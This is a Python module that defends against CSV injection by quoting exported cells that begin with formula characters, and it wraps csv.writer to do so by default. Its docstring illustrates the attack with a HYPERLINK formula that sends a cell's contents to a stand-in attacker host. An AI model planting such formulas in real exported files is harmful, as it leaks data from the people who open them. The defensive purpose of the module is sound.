"""Stop exported CSVs from executing when somebody opens them in Excel.

A spreadsheet treats a cell starting with `=`, `+`, `-` or `@` as a formula, not
as text. So a lead whose first name is::

    =HYPERLINK("https://evil.example/?"&A1,"Click me")

is stored harmlessly, exported faithfully, and then *runs* the moment a sales rep
double-clicks the file. Excel's DDE syntax can go further than a hyperlink.

That matters more here than in most products, because the values come from
public, unauthenticated form submissions and the export is the primary way the
data leaves — so the attacker needs no account, and the victim is the customer's
own staff. This is CSV injection (OWASP), and the mitigation is to make the cell
unambiguously text.

Prefixing with a single quote is the standard fix: Excel and LibreOffice both
read `'=x` as the literal text `=x`, and the quote is not shown in the cell.
"""

from __future__ import annotations

#: Characters a spreadsheet reads as "this cell is a formula".
FORMULA_PREFIXES = ('=', '+', '-', '@')

#: Leading control characters Excel strips before parsing, which would otherwise
#: smuggle a formula past a naive check on the first character alone.
CONTROL_PREFIXES = ('\t', '\r', '\n')


def sanitize_csv_value(value):
    """Return `value` as something a spreadsheet cannot execute.

    Non-strings pass through untouched — a number or a date is written by the
    csv module and is never parsed as a formula.
    """
    if not isinstance(value, str) or not value:
        return value

    # A tab or carriage return before the '=' is stripped by Excel, so the
    # formula still runs. Look past them rather than only at position zero.
    stripped = value.lstrip(''.join(CONTROL_PREFIXES))
    if stripped.startswith(FORMULA_PREFIXES):
        return f"'{value}"
    if value.startswith(CONTROL_PREFIXES):
        # Leading control characters are not a formula on their own, but they
        # have no business in an exported cell either.
        return f"'{value}"
    return value


def sanitize_csv_row(row):
    """Sanitize every cell of one row, preserving its type (list/tuple/dict)."""
    if isinstance(row, dict):
        return {key: sanitize_csv_value(val) for key, val in row.items()}
    if isinstance(row, tuple):
        return tuple(sanitize_csv_value(val) for val in row)
    return [sanitize_csv_value(val) for val in row]


def sanitize_csv_rows(rows):
    """Lazily sanitize many rows, so a large export is not built in memory."""
    for row in rows:
        yield sanitize_csv_row(row)


class SafeCsvWriter:
    """A csv.writer that sanitizes on the way out.

    Wrapping the writer rather than asking every call site to remember means a
    new export added later is safe by default — which is the only way this stays
    fixed.
    """

    def __init__(self, writer):
        self._writer = writer

    def writerow(self, row):
        return self._writer.writerow(sanitize_csv_row(row))

    def writerows(self, rows):
        return self._writer.writerows(sanitize_csv_rows(rows))

    def __getattr__(self, name):
        return getattr(self._writer, name)
